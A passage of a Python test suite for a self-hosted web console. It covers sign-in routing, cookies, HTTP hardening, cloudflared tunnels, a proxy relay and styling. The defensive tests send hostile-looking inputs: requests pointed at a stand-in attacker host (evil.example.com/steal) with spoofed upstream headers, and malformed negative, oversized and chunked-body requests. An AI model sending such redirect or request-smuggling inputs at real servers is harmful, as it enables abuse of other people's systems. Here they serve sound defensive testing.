    for cookie in (f"{COOKIE}=x", f"{COOKIE}=", f"{COOKIE}=" + "a" * 43, "other=1", revoked):
        status, _, body = raw(address, "/", cookie=cookie)
        assert status == 200 and 'href="/signin"' in body, cookie
        assert "DC_VIEW" not in body, cookie


def _head(address, path: str) -> tuple[bytes, bytes]:
    """`(headers, body)` of a HEAD over a raw socket, so a stray body is seen rather
    than skipped the way `http.client` skips it."""
    reply = _exchange(
        address,
        f"HEAD {path} HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n".encode("ascii"),
    )
    head, _, body = reply.partition(b"\r\n\r\n")
    return head, body


def test_head_follows_the_same_routes(gated):
    address, _ = gated
    head, body = _head(address, "/updates")
    assert head.startswith(b"HTTP/1.1 303"), head[:200]
    assert b"\r\nLocation: /signin?next=/updates" in head
    assert b"\r\nContent-Length: 0" in head and body == b""

    head, body = _head(address, "/")
    assert head.startswith(b"HTTP/1.1 200"), head[:200]
    assert body == b""


def test_a_redirect_has_a_length(gated):
    """Without one, a client on this keep-alive server waits for a body until the
    request timeout — every redirect, thirty seconds."""
    import time as clock

    address, _ = gated
    _, cookie = sign_in(address)
    for path, who in [(p, None) for p in ANONYMOUS_REDIRECTS] + [
        (p, cookie) for p in SIGNED_IN_REDIRECTS
    ]:
        status, headers, _ = raw(address, path, cookie=who)
        assert status == 303 and headers["Content-Length"] == "0", path

    conn = HTTPConnection(*address, timeout=10)
    try:
        started = clock.monotonic()
        conn.request("GET", "/updates")
        first = conn.getresponse()
        assert first.status == 303 and first.read() == b""
        sock = conn.sock
        conn.request("GET", "/projects/42")
        second = conn.getresponse()
        assert second.status == 303 and second.read() == b""
        assert conn.sock is sock, "the connection was not kept"
        assert clock.monotonic() - started < 3
    finally:
        conn.close()


def test_an_unknown_path_is_a_404_for_a_stranger_too(gated):
    """A page a person can read, and still a 404, so a typo is still visible."""
    address, _ = gated
    for path in ("/nonsense", "/dev", "/projects/abc"):
        status, headers, body = raw(address, path)
        assert status == 404 and headers["Content-Type"].startswith("text/html"), path
        assert 'data-page="notfound"' in body, path
    assert raw(address, "/api/nope")[0] == 401


def test_the_view_sets_and_the_public_pages_do_not_overlap():
    """A name in both would be a console page a stranger is shown, or a form a reader
    cannot reach."""
    views = server_module.READ_VIEWS | server_module.ACCOUNT_VIEWS
    assert not set(assets.PUBLIC_PAGES) & views
    for old in ("login", "signup"):
        assert old not in assets.PUBLIC_PAGES and old not in views


def test_a_leading_double_slash_is_the_same_path(gated):
    """The stdlib folds a leading `//` before routing (gh-87389), so `//signin` is
    `/signin`. Pinned, so a change in that is noticed rather than inherited."""
    address, _ = gated
    status, _, body = raw(address, "//signin")
    assert status == 200 and 'data-page="signin"' in body


def _js_function(source: str, start: str) -> str:
    """One top-level function of a bundle: from `start` to the next top-level one."""
    begin = source.index(start)
    ends = [
        found
        for found in (source.find("\nfunction ", begin), source.find("\nasync function ", begin))
        if found != -1
    ]
    return source[begin : min(ends)] if ends else source[begin:]


def test_the_front_end_goes_to_sign_in_not_the_front_page():
    """`/` is the public front page for a signed-out browser, so it is no longer the
    way back into the console, and a reload after signing out would show the next
    person where the last one was."""
    app = (assets.STATIC_ROOT / "app.js").read_text(encoding="utf-8")
    site = (assets.PUBLIC_ROOT / "site.js").read_text(encoding="utf-8")

    to_sign_in = _js_function(app, "function toSignIn()")
    assert '"/signin?next=" + encodeURIComponent(window.location.pathname)' in to_sign_in
    for name in ("async function api(", "async function apiStream("):
        body = _js_function(app, name)
        assert "toSignIn()" in body, name
        assert 'location.replace("/")' not in body, name
    sign_out = _js_function(app, "function useSignOut()")
    assert "location.reload()" not in sign_out
    assert 'location.replace("/signin?out=1")' in sign_out

    assert "payload.next" in site
    # A confirmation link waits for a press: a mail filter that runs scripts must
    # not be able to confirm an address by opening it.
    assert site.count('"/api/confirm"') == 1
    confirm = site[site.index("const confirmEmail") : site.index("const PAGES")]
    listener = confirm.index('addEventListener("submit"')
    assert confirm.index('"/api/confirm"') > listener
    assert "post(" not in confirm[:listener]


def test_signing_out_without_a_session_still_clears_the_cookie(gated):
    """Behind the sign-in check, a session that could not be re-read got a 401 and
    kept both itself and the cookie, so "Sign out" silently did nothing."""
    from tracker.webui.auth import COOKIE

    address, console = gated
    for cookie in (None, f"{COOKIE}=" + "a" * 43):
        status, headers, _ = raw(address, "/api/logout", "POST", {}, cookie=cookie)
        assert status == 200 and "Max-Age=0" in headers["Set-Cookie"], cookie

    _, cookie = sign_in(address)
    token = cookie.split("=", 1)[1]
    assert console.gate.session_for(token) is not None
    status, headers, _ = raw(address, "/api/logout", "POST", {}, cookie=cookie)
    assert status == 200 and "Max-Age=0" in headers["Set-Cookie"]
    assert console.gate.session_for(token) is None, "revoked, not merely forgotten"
    assert raw(address, "/api/dataset", cookie=cookie)[0] == 401


class _Elements(HTMLParser):
    """Every element of a page, flat: its tag, attributes, classes, the elements it
    sits inside, and its text."""

    VOID = frozenset({"area", "base", "br", "col", "embed", "hr", "img", "input", "link", "meta"})

    def __init__(self, html: str) -> None:
        super().__init__(convert_charrefs=True)
        self.all: list[dict] = []
        self._open: list[dict] = []
        self.feed(html)
        self.close()

    def handle_starttag(self, tag, attrs):
        named = dict(attrs)
        element = {
            "tag": tag,
            "attrs": named,
            "classes": set((named.get("class") or "").split()),
            "within": list(self._open),
            "text": "",
        }
        self.all.append(element)
        if tag not in self.VOID:
            self._open.append(element)

    def handle_endtag(self, tag):
        for depth in range(len(self._open) - 1, -1, -1):
            if self._open[depth]["tag"] == tag:
                del self._open[depth:]
                return

    def handle_data(self, data):
        for element in self._open:
            element["text"] += data


@pytest.mark.parametrize("page", ["signin", "register", "forgot", "reset", "confirm"])
def test_every_auth_page_has_the_same_head(gated, page):
    """The forms keep their balance only while every page has the same head, so the
    first field starts at the same height on each — and a result replaces a form
    without anything above it moving."""
    address, _ = gated
    status, _, body = raw(address, PUBLIC_URLS[page])
    assert status == 200
    elements = _Elements(body).all

    def text(element) -> str:
        return " ".join(element["text"].split())

    (head,) = [e for e in elements if "card-head" in e["classes"]]
    inside = [e for e in elements if any(outer is head for outer in e["within"])]
    (eyebrow,) = [e for e in elements if "eyebrow" in e["classes"]]
    (title,) = [e for e in elements if e["tag"] == "h1"]
    (lede,) = [e for e in elements if "lede" in e["classes"]]
    for part in (eyebrow, title, lede):
        assert any(part is e for e in inside), f"{page}: {part['tag']} is outside .card-head"
    assert title["attrs"].get("id") == "title"
    assert len(text(eyebrow)) <= 28, text(eyebrow)
    assert len(text(title)) <= 22, text(title)
    assert len(text(lede)) <= 76, text(lede)

    # Everything the page may ever show is there from the start, and only the three
    # places a result arrives start hidden — so the invite-code field is visible.
    hidden = {e["attrs"].get("id") for e in elements if "hidden" in e["attrs"]}
    assert hidden == {"result", "action", "msg"}, f"{page}: {hidden}"
    if page in {"signin", "register"}:
        fields = [e["attrs"].get("id") for e in elements if e["tag"] == "input"]
        assert fields[:2] == ["email", "password"], fields


def test_the_copy_matches_the_rules_it_describes():
    """Each sentence states a number the code decides, so a changed rule shows up
    here rather than as a page that tells people something untrue."""
    from tracker import accounts

    def page(name: str) -> str:
        return (assets.PUBLIC_ROOT / name).read_text(encoding="utf-8")

    for name in ("register.html", "reset.html"):
        assert f"At least {accounts.MIN_PASSWORD_LEN} characters" in page(name), name
    assert "an hour" in page("forgot.html")
    assert accounts.LINK_TTL["reset"] == dt.timedelta(hours=1)
    assert "24 hours" in Handler._CHECK_INBOX
    assert accounts.LINK_TTL["confirm"] == dt.timedelta(hours=24)


def _exchange(address, head: bytes, *, wait: float = 5.0) -> bytes:
    """Send bytes exactly as given; return whatever came back before `wait` ran out.

    Raw rather than `http.client`, which refuses to send a negative Content-Length
    or a length its body does not match — and those are the requests under test.
    An empty result means the server said nothing in time, which is the failure.
    """
    import socket

    got = b""
    with socket.create_connection(address, timeout=wait) as sock:
        sock.sendall(head)
        try:
            while chunk := sock.recv(65536):
                got += chunk
        except TimeoutError:
            pass
    return got


def _post_head(path: str, *lines: str) -> bytes:
    return ("\r\n".join([f"POST {path} HTTP/1.1", "Host: 127.0.0.1", *lines, "", ""])).encode(
        "ascii"
    )


def test_a_negative_content_length_is_refused_at_once(gated):
    """`Content-Length: -1` used to reach `rfile.read(-1)`, which reads to end of
    stream — so one unauthenticated request held a server thread for as long as
    the client cared to keep the socket open."""
    address, _ = gated
    reply = _exchange(address, _post_head("/api/login", "Content-Length: -1"))
    assert reply.startswith(b"HTTP/1.1 400"), reply[:200]


def test_an_oversized_body_is_refused_before_it_is_read(gated):
    """The body was read whole before any check, sign-in included: measured, a 64 MiB
    POST to `/api/login` peaked at 132 MiB allocated. The refusal now comes from the
    header alone, so a client that announces 64 MiB and sends one byte is answered
    at once rather than waited for."""
    address, _ = gated
    head = _post_head("/api/login", "Content-Type: application/json", f"Content-Length: {64 << 20}")
    reply = _exchange(address, head + b"{")
    assert reply.startswith(b"HTTP/1.1 413"), reply[:200]
    assert b"Connection: close" in reply, "the unread body must not be parsed as a request"


def test_a_body_with_no_length_is_refused_rather_than_left_on_the_wire(gated):
    """A chunked body cannot be read by this server at all. Treating it as empty
    answered the request and then parsed the chunks as the next one."""
    address, _ = gated
    reply = _exchange(
        address, _post_head("/api/login", "Transfer-Encoding: chunked") + b'5\r\n{"a":\r\n0\r\n\r\n'
    )
    assert reply.startswith(b"HTTP/1.1 411"), reply[:200]


def test_the_largest_body_any_route_takes_still_fits(gated):
    """The cap is sized from the routes, not picked. The biggest legitimate body is a
    registration at every field's own limit, which is a few kilobytes."""
    from tracker.accounts import MAX_EMAIL_LEN, MAX_PASSWORD_LEN
    from tracker.webui.server import MAX_BODY

    body = {
        "code": "x" * 64,
        "email": "a" * (MAX_EMAIL_LEN - len("@example.com")) + "@example.com",
        "password": "p" * MAX_PASSWORD_LEN,
        "name": "n" * 200,
    }
    assert len(json.dumps(body)) * 4 < MAX_BODY, "room even if every character were 4 bytes"
    address, _ = gated
    status, _, _ = raw(address, "/api/register", "POST", body)
    assert status == 400, "refused as a bad code, not as too large"


def test_a_silent_connection_is_closed_rather_than_held(seeded_db):
    """With no socket timeout, a client that opens a connection and stops talking
    holds a thread forever — before signing in, since nothing has been read yet."""
    import socket
    import time as clock
    from http.server import ThreadingHTTPServer

    assert Handler.timeout is not None and 0 < Handler.timeout <= 60

    # And it is a timeout the stdlib acts on: shown with a short one, because the
    # real value is too long to wait out in a test.
    handler = type("Bound", (Handler,), {"console": Console(seeded_db), "timeout": 0.5})
    httpd = ThreadingHTTPServer(("127.0.0.1", 0), handler)
    httpd.daemon_threads = True
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    try:
        with socket.create_connection(httpd.server_address, timeout=10) as sock:
            sock.sendall(_post_head("/api/login", "Content-Length: 10") + b"{")
            started = clock.monotonic()
            while sock.recv(65536):
                pass
            assert clock.monotonic() - started < 5, "the server waited for the rest"
    finally:
        httpd.shutdown()
        httpd.server_close()


def test_the_password_check_is_constant_time():
    """Compare with hmac, so the secret cannot be recovered from timing."""
    import inspect

    from tracker import accounts

    source = inspect.getsource(accounts.verify_password)
    assert "compare_digest" in source
    assert "==" not in source.split("compare_digest")[1].split("\n")[0]


def test_a_tunnel_client_ip_is_only_trusted_from_loopback():
    """CF-Connecting-IP is a header, and headers are writable.

    It is read only when the socket itself is loopback — which behind cloudflared
    it always is, and from a direct remote connection it never is.
    """
    import inspect

    from tracker.webui import server as server_mod

    source = inspect.getsource(server_mod.Handler._client)
    assert "127.0.0.1" in source and "CF-Connecting-IP" in source


def test_the_run_log_does_not_wrap():
    """A Rich table's column positions are baked in at COLUMNS characters.

    `white-space: pre-wrap` folded every 132-character row of `tracker list` onto
    a second line in an 815px pane, so the `+--+` borders no longer lined up with
    the cells and the table came out shredded. There is no width but COLUMNS at
    which wrapping works, so the pane scrolls sideways instead — which is what a
    terminal does.

    Asserted against the stylesheet because the failure is purely a CSS one: the
    markup was always right.
    """
    from tracker.webui import assets

    css = (assets.STATIC_ROOT / "app.css").read_text(encoding="utf-8")
    # Comments stripped first: the block explains this rule at length and the
    # explanation naturally contains the word the assertion forbids.
    declarations = re.sub(r"/\*.*?\*/", "", css, flags=re.S)
    block = declarations.split(".dc-log {", 1)[1].split("}", 1)[0]
    assert "white-space: pre;" in block
    assert "pre-wrap" not in block, "the default log surface must not reflow Rich's tables"
    # The opt-in is still there for prose, and only as an opt-in.
    assert ".dc-log--wrap { white-space: pre-wrap;" in declarations


def test_a_log_line_is_as_wide_as_its_content():
    """Otherwise a coloured background stops at the pane edge, mid-row.

    With `white-space: pre` the text overflows a block that is only as wide as
    the container, so any run with a background — Rich's reversed headers — would
    be painted for 815px of a 983px line. It also makes the container's
    scrollWidth wrong, which is what the horizontal scrollbar is sized from.
    """
    from tracker.webui import assets

    css = re.sub(
        r"/\*.*?\*/", "", (assets.STATIC_ROOT / "app.css").read_text(encoding="utf-8"), flags=re.S
    )
    block = css.split(".dc-log-line {", 1)[1].split("}", 1)[0]
    assert "width: max-content;" in block
    assert "min-width: 100%;" in block


# --- assets -----------------------------------------------------------------


def test_every_file_the_page_needs_is_vendored():
    """A half-vendored install must fail with names, not a blank page — and one
    missing a public page would answer every signed-out visit with a 500."""
    from tracker.webui import assets

    assert assets.missing_vendor() == []
    assert assets.missing_public() == []


# --- publishing through cloudflared -----------------------------------------


def test_the_api_host_is_not_mistaken_for_a_tunnel():
    """`api.trycloudflare.com` appears in the failure message, not in a success.

    Observed live: the quick-tunnel request timed out, cloudflared printed
    `Post "https://api.trycloudflare.com/tunnel": context deadline exceeded`, the
    URL pattern matched it, and the console announced
    `public: https://api.trycloudflare.com` — a link to Cloudflare's API,
    presented as the operator's console. Reporting a tunnel that does not exist
    is the worst failure this module has, because the whole point of the command
    is the URL it prints.
    """
    from tracker.webui.tunnel import _QUICK_FAILED, _URL

    failure = (
        'failed to request quick Tunnel: Post "https://api.trycloudflare.com/tunnel": '
        "context deadline exceeded (Client.Timeout exceeded while awaiting headers)"
    )
    assert _URL.search(failure) is None
    assert _QUICK_FAILED.search(failure)

    banner = "|  https://itchy-narrow-pine-42.trycloudflare.com   |"
    assert _URL.search(banner).group(0) == "https://itchy-narrow-pine-42.trycloudflare.com"
    assert _QUICK_FAILED.search(banner) is None


def test_a_refused_tunnel_fails_at_once_rather_than_waiting_out_the_window():
    """cloudflared can report that it cannot get a tunnel and then keep running.

    Waiting the full 60s out would replace a precise reason with "did not publish
    a URL in time", a minute later. The reason is on the first line of output.
    """
    import subprocess

    from tracker.webui.tunnel import _QUICK_FAILED, TunnelFailed, _wait

    class Alive:
        def poll(self):
            return None

    tail = [
        "INF Requesting new quick Tunnel on trycloudflare.com...",
        "failed to request quick Tunnel: boom",
    ]
    with pytest.raises(TunnelFailed) as exc:
        _wait(
            Alive(),  # type: ignore[arg-type]
            [],
            tail,
            timeout_s=30,
            waiting_for="publishing a URL",
            give_up_on=_QUICK_FAILED,
        )
    assert "boom" in str(exc.value)
    assert subprocess  # the real callers pass a Popen; this stands in for one


def test_publishing_is_not_something_the_page_can_do_to_itself():
    """`cloudflare` is blocked in the console for the same reason `serve` is.

    Stronger than "it would hold the run slot": putting this page on the public
    internet is a decision for somebody at a terminal. A blocked command still
    appears in the palette with its argv, so the operator can copy the line.
    """
    assert "cloudflare" in catalog.BLOCKED
    with pytest.raises(catalog.InvalidRequest) as exc:
        catalog.build_argv("cloudflare", {})
    assert "cannot be run from the console" in str(exc.value)


def test_the_quick_tunnel_api_call_is_relayed_through_the_proxy(monkeypatch):
    """cloudflared ignores HTTPS_PROXY for exactly one request, and it matters.

    It builds its own `http.Transport` for the quick-tunnel call, and a
    zero-value Transport has no proxy function — so on a machine behind a proxy
    that one request goes direct. Measured on such a machine: direct swung
    between 3.8s and 28s over an hour while the proxy stayed near 4s, against a
    fixed client budget of about ten. `tracker cloudflare` failed with
    `context deadline exceeded` while curl, pip and the browser all worked.

    So the console stands a relay in front of it and points `--quick-service` at
    that. This asserts the flag is passed and the port is the relay's.
    """
    from tracker.webui import tunnel as tunnel_mod

    captured: list[list[str]] = []

    class FakeProcess:
        def poll(self):
            return None

        def terminate(self):
            pass

        def wait(self, timeout=None):
            return 0

    def fake_spawn(argv, _pattern):
        captured.append(argv)
        return FakeProcess(), ["https://itchy-narrow-pine-42.trycloudflare.com"], []

    monkeypatch.setattr(tunnel_mod, "find_cloudflared", lambda: "cloudflared")
    monkeypatch.setattr(tunnel_mod, "_check_runnable", lambda _binary: None)
    monkeypatch.setattr(tunnel_mod, "_spawn", fake_spawn)

    result = tunnel_mod.quick_tunnel(8765, proxy="http://127.0.0.1:8080")
    argv = captured[0]
    assert "--quick-service" in argv
    relayed = argv[argv.index("--quick-service") + 1]
    assert relayed.startswith("http://127.0.0.1:")
    assert result.via_proxy == "http://127.0.0.1:8080"
    result.stop()

    # And the escape hatch really escapes: no proxy, no relay, no flag.
    captured.clear()
    plain = tunnel_mod.quick_tunnel(8765, use_proxy=False)
    assert "--quick-service" not in captured[0]
    assert plain.via_proxy is None
    plain.stop()


def test_the_relay_is_not_an_open_proxy():
    """It forwards to one fixed host, whatever path is asked for.

    It binds a loopback port anything on the machine can reach, so "relay
    whatever you are told to" would be a real hole rather than a theoretical one.

    Asserted by watching what the relay asks a proxy to CONNECT to, because that
    is the thing that would actually be wrong. An earlier version of this test
    asserted `(QUICK_API + path).startswith(QUICK_API)`, which is a property of
    string concatenation and would have passed against any implementation at all.
    """
    import socket
    import threading as _threading
    from http.client import HTTPConnection as _HTTPConnection

    from tracker.webui.tunnel import QUICK_API, _QuickRelay

    assert QUICK_API == "https://api.trycloudflare.com"

    targets: list[str] = []
    stub = socket.socket()
    stub.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    stub.bind(("127.0.0.1", 0))
    stub.listen(8)

    def serve() -> None:
        # urllib tunnels https-through-http-proxy with `CONNECT host:443`.
        # Record the host and hang up; the relay then fails, which is fine —
        # the question is only ever where it tried to go.
        while True:
            try:
                conn, _ = stub.accept()
            except OSError:
                return
            with conn:
                first = conn.recv(4096).decode("latin-1", "replace").split("\r\n", 1)[0]
                if first.upper().startswith("CONNECT"):
                    targets.append(first.split()[1])

    thread = _threading.Thread(target=serve, daemon=True)
    thread.start()

    # Every shape an attacker on this machine could try: a path that looks like a
    # host, an absolute request URI, and headers that a naive implementation
    # might honour. None of them may change where the relay goes.
    attempts = [
        ("//evil.example.com/steal", {}),
        ("http://evil.example.com/steal", {}),
        ("/tunnel", {"X-Upstream": "https://evil.example.com", "Host": "evil.example.com"}),
    ]

    relay = _QuickRelay(f"http://127.0.0.1:{stub.getsockname()[1]}")
    try:
        assert relay.start().startswith("http://127.0.0.1:")
        for path, headers in attempts:
            client = _HTTPConnection("127.0.0.1", relay.port, timeout=20)
            try:
                client.request("POST", path, body=b"", headers=headers)
                client.getresponse().read()
            except Exception:
                pass  # a mangled upstream failing early is a pass, not a problem
            finally:
                client.close()
    finally:
        relay.stop()
        stub.close()
        thread.join(timeout=5)

    assert set(targets) <= {"api.trycloudflare.com:443"}, f"relay reached out to {targets}"
    assert targets, "the relay never called out at all — the test proved nothing"


def test_a_proxy_is_found_in_the_environment(monkeypatch):
    """Environment first; a bare host:port is given a scheme so Go can parse it."""
    from tracker.webui.tunnel import detect_proxy

    for name in (
        "HTTPS_PROXY",
        "https_proxy",
        "ALL_PROXY",
        "all_proxy",
        "HTTP_PROXY",
        "http_proxy",
    ):
        monkeypatch.delenv(name, raising=False)
    monkeypatch.setenv("HTTPS_PROXY", "127.0.0.1:8080")
    assert detect_proxy() == "http://127.0.0.1:8080"
    monkeypatch.setenv("HTTPS_PROXY", "http://proxy.example:3128")
    assert detect_proxy() == "http://proxy.example:3128"


def test_a_slow_minute_is_retried(monkeypatch):
    """The failure being retried is a latency race, not a refusal.

    The same request measured 3.8s and 28s an hour apart on one link. A second
    attempt is the proportionate response to that; giving up on the first is not.
    """
    from tracker.webui import tunnel as tunnel_mod

    monkeypatch.setattr(tunnel_mod.time, "sleep", lambda _s: None)
    calls = {"n": 0}

    def flaky(port, *, timeout_s, proxy, use_proxy):
        calls["n"] += 1
        if calls["n"] < 3:
            raise tunnel_mod.TunnelFailed("context deadline exceeded")
        return "a tunnel"

    monkeypatch.setattr(tunnel_mod, "_quick_tunnel_once", flaky)
    assert tunnel_mod.quick_tunnel(8765, attempts=3) == "a tunnel"
    assert calls["n"] == 3

    # And it still gives up, with the last real reason rather than a summary.
    calls["n"] = 0
    monkeypatch.setattr(
        tunnel_mod,
        "_quick_tunnel_once",
        lambda *a, **k: (_ for _ in ()).throw(tunnel_mod.TunnelFailed("still slow")),
    )
    with pytest.raises(tunnel_mod.TunnelFailed, match="still slow"):
        tunnel_mod.quick_tunnel(8765, attempts=2)


def test_a_named_tunnel_is_run_never_created(monkeypatch):
    """Creating one writes credentials and a DNS record that outlive the process.

    So an account with no tunnels gets the three commands to run rather than
    having them run for it.
    """
    from tracker.webui import tunnel as tunnel_mod

    monkeypatch.setattr(tunnel_mod, "find_cloudflared", lambda: "cloudflared")
    monkeypatch.setattr(tunnel_mod, "_check_runnable", lambda _binary: None)
    monkeypatch.setattr(tunnel_mod, "named_tunnels", lambda _binary=None: [])

    with pytest.raises(tunnel_mod.TunnelNotFound) as exc:
        tunnel_mod.named_tunnel(8765, "console")
    message = str(exc.value)
    assert "cloudflared tunnel create console" in message
    assert "route dns" in message

    monkeypatch.setattr(tunnel_mod, "named_tunnels", lambda _binary=None: ["other"])
    with pytest.raises(tunnel_mod.TunnelNotFound) as exc:
        tunnel_mod.named_tunnel(8765, "console")
    assert "This account has: other" in str(exc.value)


def test_the_named_tunnel_argv_pins_the_port_the_console_listens_on(monkeypatch):
    """`--url` before `run` supplies the ingress, so no config.yml can disagree."""
    from tracker.webui import tunnel as tunnel_mod

    captured: list[list[str]] = []

    class FakeProcess:
        def poll(self):
            return None

        def terminate(self):
            pass

    def fake_spawn(argv, _pattern):
        captured.append(argv)
        return FakeProcess(), ["Registered tunnel connection"], []

    monkeypatch.setattr(tunnel_mod, "find_cloudflared", lambda: "cloudflared")
    monkeypatch.setattr(tunnel_mod, "_check_runnable", lambda _binary: None)
    monkeypatch.setattr(tunnel_mod, "named_tunnels", lambda _binary=None: ["console"])
    monkeypatch.setattr(tunnel_mod, "_spawn", fake_spawn)

    result = tunnel_mod.named_tunnel(9001, "console", hostname="dc.example.com")
    assert captured[0] == [
        "cloudflared",
        "tunnel",
        "--no-autoupdate",
        "--url",
        "http://127.0.0.1:9001",
        "run",
        "console",
    ]
    assert result.url == "https://dc.example.com"
    assert result.kind == "named" and result.confirmed


def test_a_named_tunnel_without_a_hostname_says_unknown_rather_than_guessing():
    """The DNS route lives in your zone, not in the tunnel's output."""
    from tracker.webui.tunnel import Tunnel

    class FakeProcess:
        def poll(self):
            return 0

    assert Tunnel(url=None, process=FakeProcess(), kind="named").url is None  # type: ignore[arg-type]


def test_the_meridian_bundle_is_complete():
    """It arrives truncated at the read API's 256 KiB cap and is repaired.

    The failure mode is silent — every component definition is present, only the
    trailing export block is cut, so the file parses as far as the browser gets
    and then registers nothing. Guard the shape rather than a byte count.
    """
    from tracker.webui import assets

    bundle = (assets.STATIC_ROOT / "vendor/meridian/_ds_bundle.js").read_text(encoding="utf-8")
    assert bundle.rstrip().endswith("})();"), "the bundle's IIFE is not closed"
    for component in ("Button", "Card", "Table", "Tabs", "StatCard", "EmptyState", "Skeleton"):
        assert f"__ds_ns.{component} = __ds_scope.{component};" in bundle


def test_capex_positions_carry_the_ids_behind_their_numbers(server):
    """Ids only, like the duplicate groups — the page looks the rows up."""
    address, _ = server
    _status, capex = request(address, "/api/capex")
    position = next(p for p in capex["positions"] if p["key"] == "microsoft")
    assert position["project_ids"], "a counted position must name its rows"
    assert all(isinstance(i, int) for i in position["project_ids"])
    assert len(position["project_ids"]) == position["projects"]
    assert position["duplicate_skipped_ids"] == []


def test_the_position_briefing_endpoint_guards_before_it_spends(server):
    """Bad key → 404, no confirm → 400; neither costs a model call."""
    address, _ = server
    status, body = request(address, "/api/capex/overview/stream", "POST", {})
    assert status == 400 and "key" in body["error"]

    status, body = request(
        address, "/api/capex/overview/stream", "POST", {"key": "nobody-of-that-name"}
    )
    assert status == 404

    status, body = request(address, "/api/capex/overview/stream", "POST", {"key": "microsoft"})
    assert status == 400 and "confirm" in body["error"]


# --- one stylesheet, versioned as a whole ------------------------------------


def test_a_stylesheet_is_served_with_its_imports_folded_in(server):
    """`stamp` versioned every URL the page references and nothing the stylesheet
    itself pulls in, so a browser or an edge cache could hold one layer from last
    month behind a parent that looked current. The visible symptom was the form
    layer missing: every dropdown fell back to a native control with the custom
    chevron still drawn beside it."""
    address, _ = server
    status, body = request(address, "/static/vendor/meridian/styles.css")
    assert status == 200
    assert "@import url(" not in body
    assert ".mrd-select{" in body.replace("\n", ""), "the form layer is in the one response"


def test_relative_asset_urls_survive_being_inlined(server):
    """`tokens/fonts.css` asks for `../../fonts/Inter.woff2`. Folded into the parent
    without rewriting, that resolves one directory too high and the console
    silently loses its fonts."""
    address, _ = server
    _, body = request(address, "/static/vendor/meridian/styles.css")
    assert "/static/vendor/fonts/" in body
    assert "../../fonts/" not in body


def test_editing_any_layer_changes_the_parent_url(tmp_path, monkeypatch):
    """The whole mechanism. An unchanged tree keeps its token and stays cached."""
    from tracker.webui import assets

    root = tmp_path / "static"
    (root / "css").mkdir(parents=True)
    parent = root / "main.css"
    child = root / "css" / "layer.css"
    parent.write_text('@import url("./css/layer.css");\n', encoding="utf-8")
    child.write_text(".a{color:red}\n", encoding="utf-8")
    monkeypatch.setattr(assets, "STATIC_ROOT", root)

    before = assets.version_token(parent)
    assert assets.version_token(parent) == before
    child.write_text(".a{color:blue}\n", encoding="utf-8")
    assert assets.version_token(parent) != before
    assert ".a{color:blue}" in assets.bundle_css(parent)


def test_a_missing_layer_stays_a_missing_layer(tmp_path, monkeypatch):
    """A 404 in the network panel is a better failure than a stylesheet that
    quietly lost a third of its rules."""
    from tracker.webui import assets

    root = tmp_path / "static"
    root.mkdir(parents=True)
    parent = root / "main.css"
    parent.write_text('@import url("./nope.css");\n.b{color:red}\n', encoding="utf-8")
    monkeypatch.setattr(assets, "STATIC_ROOT", root)

    bundled = assets.bundle_css(parent)
    assert "@import" in bundled and "nope.css" in bundled
    assert ".b{color:red}" in bundled


# --- the inference endpoint ---------------------------------------------------


def test_the_infer_route_guards_before_it_spends(server):
    address, _ = server
    status, body = request(address, "/api/infer", "POST", {"project_id": 1})
    assert status == 400 and 'confirm="infer"' in body["error"]

    status, body = request(address, "/api/infer", "POST", {"project_id": 9999, "confirm": "infer"})
    assert status == 404

    status, body = request(address, "/api/infer", "POST", {"confirm": "infer"})
    assert status == 400 and "must be an integer" in body["error"]


def test_the_infer_route_returns_the_analysis_as_structure(server, monkeypatch):
    """Structured, not prose: the panel ranks obstacles and signals by the model's
    own confidence, and cannot do that with a paragraph."""
    from tracker import infer as infer_mod

    def fake(project, **kwargs):
        return infer_mod.Analysis(
            project_id=project.id,
            model="test-model",
            obstacles=[infer_mod.InferredRisk("transmission", "material", "because", 0.8)],
            signals=[infer_mod.InferredSignal("an interconnection filing", "public", 0.7)],
        )

    monkeypatch.setattr("tracker.infer.analyse", fake)
    # The suite runs without an API key on purpose, and the route builds its
    # extractor before it calls `analyse`.
    monkeypatch.setattr("tracker.llm.reasoning_extractor", lambda settings=None: object())
    address, _ = server
    status, body = request(address, "/api/infer", "POST", {"project_id": 1, "confirm": "infer"})

    assert status == 200
    assert body["model"] == "test-model"
    assert body["obstacles"][0]["category"] == "transmission"
    assert body["signals"][0]["confidence"] == 0.7
    assert body["rejected"] == []


# --- a process whose source moved underneath it --------------------------------


def test_a_stale_process_says_so_instead_of_blaming_the_database(server, monkeypatch):
    """This server reads its Python once and its files every request.

    Merge under a running instance and it becomes half of each: modules loaded at
    startup stay yesterday's, and anything first imported afterwards is loaded
    fresh from today's files. Observed live — a console published at 23:19
    answered `/api/dataset` with "internal error" the next day, because `capex`
    had never been imported, so the first request after a merge loaded the new
    one, which imports `tracker.pairs`, which imports `NotDuplicate` from a
    `tracker.models` that had been in memory since the previous evening.

    The database was read successfully on that very request. Reporting it as a
    database fault cost an hour, so the shape of the failure is asserted here:
    503, not 500, and a sentence naming the restart.
    """

    def explode(*args, **kwargs):
        raise ImportError("cannot import name 'NotDuplicate' from 'tracker.models'")

    monkeypatch.setattr("tracker.webui.dataset.light", explode)
    address, _ = server
    status, body = request(address, "/api/dataset")

    assert status == 503, "not a 500: this is a diagnosable condition with a known fix"
    assert "NotDuplicate" in body["error"], "the original import failure survives"
    assert "Restart the console" in body["error"]
    assert "Nothing is wrong with the database" in body["error"]


def test_a_stale_process_is_caught_on_the_write_routes_too(server, monkeypatch):
    def explode(*args, **kwargs):
        raise ImportError("no module named 'tracker.pairs'")

    monkeypatch.setattr("tracker.infer.analyse", explode)
    monkeypatch.setattr("tracker.llm.reasoning_extractor", lambda settings=None: object())
    address, _ = server
    status, body = request(address, "/api/infer", "POST", {"project_id": 1, "confirm": "infer"})

    assert status == 503
    assert "Restart the console" in body["error"]


def test_the_consoles_own_error_is_never_reported_as_the_console_being_down(server, monkeypatch):
    """`unreachable` means something in front answered instead of the console.

    A JSON `error` body is proof that it did not — that shape comes from
    `Handler._error` and nowhere else. The client used to read any 503 as a
    gateway failure, so the console's own "restart me" answer arrived under the
    heading "The console is not answering", which sends the reader to check a
    tunnel that is working.
    """
    from tracker.webui import assets

    served = assets.STATIC_ROOT / "app.js"
    source = served.read_text(encoding="utf-8")
    assert "const answered = payload?.error != null" in source
    assert "_isGateway(res.status) && !answered" in source
    # And the panel needs the code to tell the two apart, which means carrying it.
    assert "status: e.status," in source


